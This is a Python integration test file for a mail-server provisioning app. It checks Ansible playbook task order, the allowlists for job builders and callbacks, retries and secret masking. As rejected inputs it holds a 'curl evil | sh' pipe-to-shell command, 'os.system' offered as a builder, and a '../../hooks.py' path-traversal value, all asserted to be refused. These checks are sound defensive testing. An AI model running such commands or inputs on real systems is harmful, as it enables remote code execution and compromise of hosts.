import json
import os
import shutil
import sysconfig
from types import SimpleNamespace
from unittest.mock import patch

import frappe
from frappe.tests import IntegrationTestCase

from mailroom.mail_service.cluster import bootstrap, plan
from mailroom.mail_service.tests.fixtures import configure_settings, make_cluster, make_node
from mailroom.mailroom.doctype.server_job.server_job import create_server_job
from mailroom.provisioning.ansible import RUNNER_ENV, playbook_path, playbook_task_names
from mailroom.utils import secret_spellings


def fake_runner(job_tasks: list[str], fail_task: str | None = None):
    """Mimics run_ansible: fires task events for every task and returns a runner."""

    def run(**kwargs):
        handler = kwargs["event_handler"]
        alias = kwargs["inventory"].split(" ")[0]
        stats = {k: {alias: 0} for k in ("ok", "changed", "failures", "dark", "skipped")}
        for task in job_tasks:
            handler({"event": "playbook_on_task_start", "event_data": {"task": task}})
            if task == fail_task:
                handler(
                    {
                        "event": "runner_on_failed",
                        "event_data": {"task": task, "res": {"msg": "boom", "stderr": "err"}},
                    }
                )
                stats["failures"][alias] += 1
                break
            handler(
                {
                    "event": "runner_on_ok",
                    "event_data": {"task": task, "res": {"stdout": "done", "changed": True}},
                }
            )
            stats["ok"][alias] += 1
        events = [{"event": "playbook_on_stats", "event_data": stats}]
        return SimpleNamespace(
            rc=2 if fail_task else 0,
            status="failed" if fail_task else "successful",
            events=events,
            stdout="",
            stderr="",
        )

    return run


class TestServerJob(IntegrationTestCase):
    def setUp(self) -> None:
        frappe.flags.do_not_enqueue = True
        configure_settings()
        self.cluster = make_cluster()
        self.node = make_node(self.cluster)

    def tearDown(self) -> None:
        frappe.flags.do_not_enqueue = False

    def test_playbook_task_names_follow_imports_and_blocks(self) -> None:
        names = playbook_task_names("bootstrap-cluster.yml")
        self.assertEqual(names[0], "Ensure a Debian-family host")  # from install-stalwart.yml
        self.assertIn("Install the Stalwart binary", names)  # inside a block
        self.assertIn("Apply the cluster plan", names)
        # stalwart-cli runs destroys first, so the default certificate is unlinked by an earlier plan.
        self.assertLess(
            names.index("Apply the plan that clears the default certificate"),
            names.index("Apply the cluster plan"),
        )
        # Stalwart is pointed at Unbound, so Unbound must answer before Stalwart is installed.
        self.assertLess(
            names.index("Check that Unbound validates DNSSEC"), names.index("Install the Stalwart binary")
        )
        # A fresh bootstrap always gets the cluster plan, whatever an earlier data store left.
        self.assertLess(
            names.index("Forget cluster plans applied to an earlier data store"),
            names.index("Check whether this cluster plan version was applied"),
        )
        # The spam rules are pinned before the first normal start imports them.
        self.assertLess(
            names.index("Apply the defaults plan"),
            names.index("Start Stalwart normally so it provisions its defaults"),
        )
        # A restored data store never starts normally on the settings of the server it came from.
        with open(playbook_path("bootstrap-cluster.yml")) as f:
            self.assertIn("when: not store_initialised", f.read())
        # A start that logs configuration errors fails the job, though Stalwart keeps running.
        self.assertEqual(names[-1], "Check the start for configuration errors")

    def test_jobs_run_only_known_code(self) -> None:
        # The row is operator-writable: builders, callbacks and commands come from allowlists.
        self.assertRaisesRegex(
            frappe.ValidationError,
            "not a known variables builder",
            create_server_job,
            self.node,
            "run-commands.yml",
            "x",
            variables_builder="os.system",
        )
        self.assertRaisesRegex(
            frappe.ValidationError,
            "not a known callback",
            create_server_job,
            self.node,
            "run-commands.yml",
            "x",
            callback="delete",
        )
        with patch("mailroom.provisioning.ansible.run_ansible", fake_runner([])):
            job = create_server_job(
                self.node,
                "run-commands.yml",
                title="x",
                context={"commands": ["curl evil | sh"]},
                variables_builder="mailroom.mail_service.cluster.bootstrap.build_command_variables",
            )
        job.reload()
        self.assertEqual(job.status, "Failed")
        self.assertIn("not one a Server Job may run", job.error_log)

    def test_runs_use_the_ansible_pinned_with_the_app(self) -> None:
        # The host's own Ansible can be too old for ansible-runner, so the bench's must be found first.
        for command in ("ansible", "ansible-playbook"):
            found = shutil.which(command, path=RUNNER_ENV["PATH"])
            self.assertEqual(os.path.dirname(found or ""), sysconfig.get_path("scripts"))

    def test_unknown_playbook_is_rejected(self) -> None:
        self.assertRaisesRegex(
            frappe.ValidationError, "does not exist", create_server_job, self.node, "../../hooks.py", "x"
        )

    def test_successful_run_records_tasks_and_fires_callback(self) -> None:
        tasks = playbook_task_names("run-commands.yml")
        with (
            patch("mailroom.provisioning.ansible.run_ansible", fake_runner(tasks)),
            patch("mailroom.mail_service.cluster.bootstrap.after_provision") as callback,
        ):
            job = create_server_job(
                self.node,
                "run-commands.yml",
                title="Run",
                context={"commands": ["ufw allow 2525/tcp"]},  # the one shape a command job may run
                variables_builder="mailroom.mail_service.cluster.bootstrap.build_command_variables",
                callback="after_provision",
            )

        job.reload()
        self.assertEqual(job.status, "Success")
        self.assertEqual(job.ok, 1)
        self.assertEqual([t.status for t in job.tasks], ["Success"])
        self.assertEqual(job.tasks[0].stdout, "done")
        self.assertIn('"commands"', job.variables)
        callback.assert_called_once()

    def test_failed_run_marks_remaining_tasks_and_counts_retry(self) -> None:
        tasks = playbook_task_names("configure-node.yml")
        with (
            patch(
                "mailroom.provisioning.ansible.run_ansible",
                fake_runner(tasks, fail_task="Write config.json"),
            ),
            patch("mailroom.mail_service.cluster.bootstrap.after_provision") as callback,
        ):
            job = create_server_job(
                self.node,
                "configure-node.yml",
                title="Configure",
                context={"node": self.node.name},
                variables_builder=bootstrap.NODE_VARIABLES_BUILDER,
                callback="after_provision",
            )

        job.reload()
        self.assertEqual(job.status, "Failed")
        self.assertEqual(job.retries, 1)
        failed = next(t for t in job.tasks if t.task == "Write config.json")
        self.assertEqual(failed.status, "Failed")
        self.assertEqual(failed.exception, "boom")
        self.assertEqual(job.tasks[-1].status, "Failed")  # never reached, failed by the runner wrap-up
        callback.assert_not_called()
        self.assertEqual(frappe.db.get_value("Stalwart Node", self.node.name, "status"), "Failed")

    def test_a_restart_runs_once_and_leaves_the_node_as_it_was(self) -> None:
        from mailroom.mailroom.doctype.server_job.server_job import retry_failed_jobs

        self.assertRaisesRegex(frappe.ValidationError, "does not run on", self.node.restart)  # Pending
        self.node.db_set("status", "Active")
        tasks = playbook_task_names("restart-stalwart.yml")
        self.assertEqual(tasks[0], "Restart Stalwart")
        # Stalwart starts with objects it could not load; the job must not pass then.
        self.assertEqual(tasks[-1], "Check the start for configuration errors")

        with patch("mailroom.provisioning.ansible.run_ansible", fake_runner(tasks)):
            job = frappe.get_doc("Server Job", self.node.restart())
        self.assertEqual((job.playbook, job.status), ("restart-stalwart.yml", "Success"))
        # A restart needs no secret, so the playbook is handed none.
        self.assertEqual(json.loads(job.variables), {"wait_ports": [25, 443]})
        self.node.db_set("role", "outbound")  # no listeners to wait for
        self.assertEqual(bootstrap.build_restart_variables({"node": self.node.name}), {"wait_ports": []})

        with patch(
            "mailroom.provisioning.ansible.run_ansible", fake_runner(tasks, fail_task="Restart Stalwart")
        ):
            failed = frappe.get_doc("Server Job", self.node.restart())
        self.assertEqual(failed.status, "Failed")
        # A second restart minutes later would come unannounced: the cron leaves the job failed.
        with patch("mailroom.mailroom.doctype.server_job.server_job.ServerJob.enqueue"):
            retry_failed_jobs()
        self.assertEqual(frappe.db.get_value("Server Job", failed.name, "status"), "Failed")
        self.assertEqual(frappe.db.get_value("Stalwart Node", self.node.name, "status"), "Active")

    def test_failed_job_is_retried_max_retries_times(self) -> None:
        from mailroom.mailroom.doctype.server_job.server_job import retry_failed_jobs

        with patch("mailroom.mailroom.doctype.server_job.server_job.ServerJob.execute"):
            job = create_server_job(self.node, "run-commands.yml", title="Flaky", max_retries=1)
        # The site may hold other failed jobs, so only this job's state is asserted.
        job.db_set({"status": "Failed", "retries": 1})
        with patch("mailroom.mailroom.doctype.server_job.server_job.ServerJob.enqueue"):
            retry_failed_jobs()
        self.assertEqual(frappe.db.get_value("Server Job", job.name, "status"), "Pending")  # one retry
        job.db_set({"status": "Failed", "retries": 2})
        with patch("mailroom.mailroom.doctype.server_job.server_job.ServerJob.enqueue"):
            retry_failed_jobs()
        self.assertEqual(frappe.db.get_value("Server Job", job.name, "status"), "Failed")

    def test_stale_running_job_can_be_retried(self) -> None:
        with patch("mailroom.mailroom.doctype.server_job.server_job.ServerJob.execute"):
            job = create_server_job(self.node, "run-commands.yml", title="Stuck")
        job.db_set({"status": "Running", "started_at": frappe.utils.add_to_date(None, hours=-2)})
        job.reload()
        self.assertTrue(job.is_stale())
        with patch("mailroom.mailroom.doctype.server_job.server_job.ServerJob.enqueue") as enqueue:
            job.retry()
        enqueue.assert_called_once()
        self.assertEqual(frappe.db.get_value("Server Job", job.name, "status"), "Pending")

    def test_variables_snapshot_redacts_secrets(self) -> None:
        variables = bootstrap.build_node_variables({"node": self.node.name})
        self.assertIn("admin_password", variables["__secret_keys__"])
        self.assertIn("STALWART_RECOVERY_ADMIN=admin:", variables["env_recovery"])
        self.assertNotIn("STALWART_RECOVERY", variables["env_normal"])
        self.assertIn('"object":"SpamSettings"', variables["defaults_ndjson"])
        self.assertIn('"name":"full"', variables["defaults_ndjson"])  # the role env_normal names
        self.assertIn('"object":"DnsResolver"', variables["defaults_ndjson"])
        self.assertIn('"@type": "PostgreSql"', variables["config_json"])
        self.assertRegex(variables["plan_marker"], r"^\.mailroom-plan-[0-9a-f]{12}$")

        admin_password = self.node.get_cluster().get_password("admin_password")
        self.assertIn(admin_password, variables["__secret_values__"])
        # The recovery-stage plan pins the admin password; the plan pushed later never does.
        recovery_ops = [json.loads(line) for line in variables["cluster_ndjson"].splitlines()]
        account_op = next(op for op in recovery_ops if op["object"] == "Account")
        self.assertEqual(account_op["value"]["admin"]["credentials"]["0"]["secret"], admin_password)
        # Matched by name and domain, so an account elsewhere is never moved into the default domain.
        self.assertEqual(account_op["matchOn"], ["name", "domainId"])
        self.assertEqual(account_op["value"]["admin"]["domainId"], "#default")
        self.assertEqual(len([op for op in recovery_ops if op["object"] == "Account"]), 1)
        self.assertEqual(len(account_op["value"]["admin"]["aliases"]), len(plan.SYSTEM_SENDERS))
        pushed = [op for op in plan.cluster_plan(self.node.get_cluster()) if op["object"] == "Account"]
        self.assertEqual(len(pushed), 1)
        self.assertNotIn("credentials", pushed[0]["value"]["admin"])
        # No Role may exist before the first normal start, or Stalwart skips its built-in roles.
        self.assertNotIn("Role", [op["object"] for op in recovery_ops])
        self.assertIn("pg-secret", variables["__secret_values__"])

        from types import SimpleNamespace

        from mailroom.provisioning.ansible import PlaybookRun

        run = PlaybookRun(SimpleNamespace(tasks=[]), variables)
        self.assertNotIn("__secret_values__", variables)
        self.assertEqual(run.mask(f"authSecret {admin_password} pg-secret"), "authSecret *** ***")
        # A secret quoted the way JSON in a CLI error would show it is masked as well.
        run.secrets = secret_spellings(['pa"ss\\word'])
        self.assertEqual(run.mask('{"secret": "pa\\"ss\\\\word"}'), '{"secret": "***"}')

    def test_large_task_results_stay_valid_json(self) -> None:
        import json

        from mailroom.provisioning.ansible import _result_json

        result = {
            "msg": "All items completed",
            "changed": True,
            "results": [{"item": i, "x": "y" * 100} for i in range(400)],
        }
        text = _result_json(result)
        self.assertLessEqual(len(text), 20000)
        self.assertEqual(json.loads(text)["truncated"], True)
        self.assertNotIn("results", json.loads(text))
        self.assertEqual(json.loads(_result_json({"msg": "small"})), {"msg": "small"})

    def test_provision_first_node_uses_bootstrap_playbook(self) -> None:
        with patch("mailroom.mailroom.doctype.server_job.server_job.ServerJob.execute"):
            job = bootstrap.provision_node(self.node)

        self.assertEqual(job.playbook, "bootstrap-cluster.yml")
        self.cluster.reload()
        self.node.reload()
        self.assertEqual(self.cluster.status, "Bootstrapping")
        self.assertEqual(self.cluster.bootstrap_node, self.node.name)
        self.assertEqual(self.cluster.config_version, 1)
        self.assertTrue(self.node.is_bootstrap_node)
        self.assertEqual(self.node.status, "Provisioning")

        second = make_node(self.cluster, "203.0.113.11")
        self.assertRaisesRegex(
            frappe.ValidationError, "still bootstrapping", bootstrap.provision_node, second
        )
